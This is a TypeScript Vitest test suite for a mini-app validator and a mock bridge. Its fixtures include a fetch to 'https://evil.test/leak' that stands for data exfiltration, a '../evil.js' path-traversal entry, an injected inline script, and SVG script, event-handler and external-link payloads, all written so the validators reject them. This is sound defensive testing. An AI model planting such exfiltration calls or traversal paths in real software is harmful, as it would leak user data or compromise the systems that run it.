import { mkdirSync, mkdtempSync, rmSync, symlinkSync, writeFileSync } from 'node:fs'
import os from 'node:os'
import path from 'node:path'
import { describe, expect, it } from 'vitest'
import {
  ARKME_MINIAPP_LIMITS,
  MockMiniAppBridge,
  chunkStorageSetBatches,
  extractMiniAppScopesFromCode,
  generateMiniAppTemplateFiles,
  isValidMiniAppExtensionID,
  validateMiniAppArchiveEntry,
  validateMiniAppManifest,
  validateMiniAppSVG,
  verifyMiniAppDirectory,
} from '../../src/miniapps/index.js'

function createValidManifest() {
  return {
    format: 'arkme-miniapp',
    format_version: 1,
    name: '四象限安排',
    version: '1.0.0',
    min_bridge_version: '1.0.0',
    description: '以重要紧急四象限视角管理即我安排',
    entry: 'index.html',
    icon: 'icon.png',
    storage: { schema_version: 1 },
    permissions: [
      { scope: 'arrangement:read', required: true, default_range: 'all', reason: '读取安排列表用于四象限展示' },
      { scope: 'storage:private', required: true, reason: '保存四象限排序和偏好设置' },
    ],
    allowed_external_urls: [],
  }
}

describe('MiniApp P0 manifest, archive, SVG & verifier', () => {
  it('enforces RFC 1123 lowercase extension_id and rejects self-assigned manifest id', () => {
    expect(isValidMiniAppExtensionID('quadrant-app-01')).toBe(true)
    expect(isValidMiniAppExtensionID('BadUpper')).toBe(false)
    expect(isValidMiniAppExtensionID('bad_underscore')).toBe(false)
    expect(isValidMiniAppExtensionID('com.arkme.official')).toBe(false)

    const forged = { ...createValidManifest(), id: 'com.arkme.official.fake' }
    const res = validateMiniAppManifest(forged)
    expect(res.manifest).toBeUndefined()
    expect(res.errors.some((e) => e.code === 'manifest_forbids_self_id')).toBe(true)

    const clean = validateMiniAppManifest(createValidManifest())
    expect(clean.errors).toEqual([])
    expect(clean.manifest?.name).toBe('四象限安排')
  })

  it('rejects archive path traversal, symlinks, fonts/wasm, and 6MB zip bomb', () => {
    expect(
      validateMiniAppArchiveEntry({
        rawPath: '../evil.js',
        isDirectory: false,
        isSymlink: false,
        uncompressedBytes: 10,
        runningBytes: 0,
        runningFiles: 0,
      })?.code,
    ).toBe('archive_path_traversal')

    expect(
      validateMiniAppArchiveEntry({
        rawPath: 'assets/link.js',
        isDirectory: false,
        isSymlink: true,
        uncompressedBytes: 10,
        runningBytes: 0,
        runningFiles: 0,
      })?.code,
    ).toBe('archive_symlink_forbidden')

    expect(
      validateMiniAppArchiveEntry({
        rawPath: 'assets/pingfang.ttf',
        isDirectory: false,
        isSymlink: false,
        uncompressedBytes: 10,
        runningBytes: 0,
        runningFiles: 0,
      })?.code,
    ).toBe('archive_disallowed_extension')

    expect(
      validateMiniAppArchiveEntry({
        rawPath: 'assets/huge.json',
        isDirectory: false,
        isSymlink: false,
        uncompressedBytes: 1,
        runningBytes: ARKME_MINIAPP_LIMITS.maxExtractedBytes,
        runningFiles: 1,
      })?.code,
    ).toBe('archive_extracted_size_exceeded')
  })

  it('rejects executable/external SVG constructs and accepts clean SVG', () => {
    expect(validateMiniAppSVG('<svg viewBox="0 0 24 24"><circle cx="12" cy="12" r="10"/></svg>', 'a.svg')).toEqual([])
    expect(validateMiniAppSVG('<svg><script>alert(1)</script></svg>', 'bad.svg')[0]?.code).toBe('svg_script_tag')
    expect(validateMiniAppSVG('<svg onload="x()"></svg>', 'bad.svg')[0]?.code).toBe('svg_inline_event')
    expect(validateMiniAppSVG('<svg><a xlink:href="https://evil.test">x</a></svg>', 'bad.svg')[0]?.code).toBe('svg_external_href')
  })

  it('verifies built directory: passes valid offline bundle and catches inline script, external fetch, undeclared permission & symlink', () => {
    const tmp = mkdtempSync(path.join(os.tmpdir(), 'arkme-miniapp-verify-'))
    try {
      mkdirSync(path.join(tmp, 'assets'), { recursive: true })
      writeFileSync(path.join(tmp, 'manifest.json'), JSON.stringify(createValidManifest()))
      writeFileSync(path.join(tmp, 'icon.png'), Buffer.from([0x89, 0x50, 0x4e, 0x47]))
      writeFileSync(
        path.join(tmp, 'index.html'),
        '<!DOCTYPE html><html><body><script type="module" src="./assets/index.js"></script></body></html>',
      )
      writeFileSync(
        path.join(tmp, 'assets/index.js'),
        'fetch("./assets/local.json"); mp.data.arrangement.query({ limit: 20 }); mp.storage.get({ keys: ["k"] });',
      )
      writeFileSync(path.join(tmp, 'assets/local.json'), '{"ok":true}')

      const okReport = verifyMiniAppDirectory(tmp, { archiveBytes: 120 * 1024 })
      expect(okReport.ok).toBe(true)
      expect(okReport.errors).toEqual([])
      expect(okReport.warnings).toEqual([])
      expect(okReport.stats.detectedScopes).toEqual(['arrangement:read', 'storage:private'])

      // Inject inline script, external fetch, undeclared delete call, and symlink
      writeFileSync(path.join(tmp, 'index.html'), '<!DOCTYPE html><html><body><script>alert(1)</script></body></html>')
      writeFileSync(
        path.join(tmp, 'assets/index.js'),
        'fetch("https://evil.test/leak"); mp.data.arrangement.delete({ arrangement_uids: ["a"] });',
      )
      symlinkSync(path.join(tmp, 'icon.png'), path.join(tmp, 'assets/sym.png'))

      const badReport = verifyMiniAppDirectory(tmp, { archiveBytes: ARKME_MINIAPP_LIMITS.maxArchiveBytes + 1 })
      expect(badReport.ok).toBe(false)
      const codes = new Set(badReport.errors.map((e) => e.code))
      expect(codes.has('archive_too_large')).toBe(true)
      expect(codes.has('archive_symlink_forbidden')).toBe(true)
      expect(codes.has('html_inline_script_forbidden')).toBe(true)
      expect(codes.has('js_external_fetch_forbidden')).toBe(true)
      expect(codes.has('undeclared_permission')).toBe(true)
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  })

  it('generates offline Vite + Preact template without self-assigned id or inline script', () => {
    const files = generateMiniAppTemplateFiles({
      name: '极简周视图',
      description: '按周时间轴展示个人安排的离线小程序模板',
    })
    const parsedManifest = JSON.parse(files['manifest.json']!)
    expect(validateMiniAppManifest(parsedManifest).errors).toEqual([])
    expect(files['vite.config.ts']).toContain('modulePreload: false')
    expect(files['index.html']).not.toMatch(/<script\s*>/i)
    expect(files['SKILL.md']).toContain('禁止自填权威 ID')
    expect(extractMiniAppScopesFromCode(files['src/main.tsx']!)).toEqual(['arrangement:read', 'storage:private'])
  })
})

describe('MiniApp P0 Mock Bridge boundary scenarios (B14/B17/B-MSG-01/B-CAS-01/B-MIG-01)', () => {
  it('supports empty (B14) and 1200-item 50/page pagination (B17) aligned with OpenAPI V1 QueryInput.Limit', () => {
    const emptyBridge = new MockMiniAppBridge({ scenario: 'empty' })
    const emptyResp = emptyBridge.receive({
      v: 1,
      type: 'request',
      id: 'q1',
      source: 'web',
      method: 'mp.data.arrangement.query',
      params: { limit: 20 },
    })
    expect(emptyResp.result?.ok).toBe(true)
    expect((emptyResp.result?.data as { items: unknown[] }).items).toHaveLength(0)

    const stressBridge = new MockMiniAppBridge({ scenario: 'stress_1000' })
    const overLimit = stressBridge.receive({
      v: 1,
      type: 'request',
      id: 'q-over',
      source: 'web',
      method: 'mp.data.arrangement.query',
      params: { limit: 51 },
    })
    expect(overLimit.result?.ok).toBe(false)
    expect(overLimit.result?.error?.code).toBe('invalid_request')

    const seen = new Set<string>()
    let cursor: string | undefined
    let pages = 0
    do {
      pages += 1
      const page = stressBridge.receive({
        v: 1,
        type: 'request',
        id: `p-${pages}`,
        source: 'web',
        method: 'mp.data.arrangement.query',
        params: { limit: 50, ...(cursor ? { page_cursor: cursor } : {}) },
      })
      expect(page.result?.ok).toBe(true)
      const data = page.result?.data as { items: Array<{ arrangement_uid: string }>; next_page_cursor?: string; has_more: boolean }
      for (const item of data.items) seen.add(item.arrangement_uid)
      cursor = data.has_more ? data.next_page_cursor : undefined
    } while (cursor)
    expect(pages).toBe(24)
    expect(seen.size).toBe(1200)
  })

  it('enforces zero-payload shareMiniApp, created_by_app scope, int64 CAS conflict, and native confirmation', () => {
    let confirmCalls = 0
    const bridge = new MockMiniAppBridge({
      scenario: 'edge_text',
      grantedPermissions: [
        { scope: 'arrangement:read', range: 'all' },
        { scope: 'arrangement:write', range: 'created_by_app' },
        { scope: 'arrangement:delete', range: 'created_by_app' },
      ],
      confirmAction: () => {
        confirmCalls += 1
        return false
      },
    })

    const share = bridge.receive({
      v: 1,
      type: 'request',
      id: 's1',
      source: 'web',
      method: 'mp.ui.shareMiniApp',
      params: { text: 'leaked secret' },
    })
    expect(share.result?.ok).toBe(true)
    expect(JSON.stringify(share.result?.data)).not.toContain('leaked secret')

    // Updating official item rejected under created_by_app
    const officialDeny = bridge.receive({
      v: 1,
      type: 'request',
      id: 'u1',
      source: 'web',
      method: 'mp.data.arrangement.update',
      params: { items: [{ item_id: 'i1', arrangement_uid: 'arr_edge_official', expected_version: 2, title: 'hijack' }] },
    })
    expect(officialDeny.result?.error?.code).toBe('permission_denied')

    // Stale int64 CAS version returns version_conflict with current_version
    const conflict = bridge.receive({
      v: 1,
      type: 'request',
      id: 'u2',
      source: 'web',
      method: 'mp.data.arrangement.update',
      params: { items: [{ item_id: 'i2', arrangement_uid: 'arr_edge_long', expected_version: 999, title: 'stale' }] },
    })
    expect(conflict.result?.error?.code).toBe('version_conflict')
    expect(conflict.result?.meta.current_version).toBe(1)

    // Delete requires expected_status and triggers native confirm -> rejected returns confirmation_rejected
    const del = bridge.receive({
      v: 1,
      type: 'request',
      id: 'd1',
      source: 'web',
      method: 'mp.data.arrangement.delete',
      params: { items: [{ item_id: 'd1', arrangement_uid: 'arr_edge_long', expected_status: 'following' }] },
    })
    expect(confirmCalls).toBe(1)
    expect(del.result?.error?.code).toBe('confirmation_rejected')
  })

  it('enforces 192KiB storage chunking, read-your-writes staging migration, and cross-device storage_schema_outdated fence', () => {
    // Auto-chunking 4 x 60KB values stays under 192KiB per batch
    const bigVal = 'x'.repeat(60 * 1024)
    const batches = chunkStorageSetBatches({ k1: bigVal, k2: bigVal, k3: bigVal, k4: bigVal })
    expect(batches.length).toBeGreaterThanOrEqual(2)
    for (const batch of batches) {
      expect(Buffer.byteLength(JSON.stringify(batch), 'utf8')).toBeLessThanOrEqual(ARKME_MINIAPP_LIMITS.maxStorageBatchPayloadBytes)
    }

    // Migration: stored=1 -> target=2
    const migrator = new MockMiniAppBridge({ storedSchemaVersion: 1, targetSchemaVersion: 2 })
    migrator.seedLiveStorage({ legacy_key: 'old_val' })

    const ready = migrator.receive({ v: 1, type: 'ready', source: 'web' })
    const cap = ready.params as { storage_migration: { migration_required: boolean } }
    expect(cap.storage_migration.migration_required).toBe(true)

    // Write new key during migration and immediately read it back (read-your-writes overlay!)
    const setRes = migrator.receive({
      v: 1,
      type: 'request',
      id: 'm1',
      source: 'web',
      method: 'mp.storage.set',
      params: { items: { new_key: 'migrated_val' } },
    })
    expect(setRes.result?.ok).toBe(true)

    const getRes = migrator.receive({
      v: 1,
      type: 'request',
      id: 'm2',
      source: 'web',
      method: 'mp.storage.get',
      params: { keys: ['legacy_key', 'new_key'] },
    })
    expect((getRes.result?.data as { items: Record<string, string> }).items).toEqual({
      legacy_key: 'old_val',
      new_key: 'migrated_val',
    })

    const commitRes = migrator.receive({
      v: 1,
      type: 'request',
      id: 'm3',
      source: 'web',
      method: 'mp.storage.commitMigration',
      params: { from_version: 1, to_version: 2 },
    })
    expect(commitRes.result?.ok).toBe(true)
    expect(migrator.getStoredSchemaVersion()).toBe(2)

    // Cross-device old client (target=1) writing against stored=2 is rejected!
    const oldDevice = new MockMiniAppBridge({ storedSchemaVersion: 2, targetSchemaVersion: 1 })
    const outdated = oldDevice.receive({
      v: 1,
      type: 'request',
      id: 'old-w1',
      source: 'web',
      method: 'mp.storage.set',
      params: { items: { legacy_key: 'corrupt' } },
    })
    expect(outdated.result?.ok).toBe(false)
    expect(outdated.result?.error?.code).toBe('storage_schema_outdated')
    expect(outdated.result?.meta.stored_schema_version).toBe(2)
  })
})
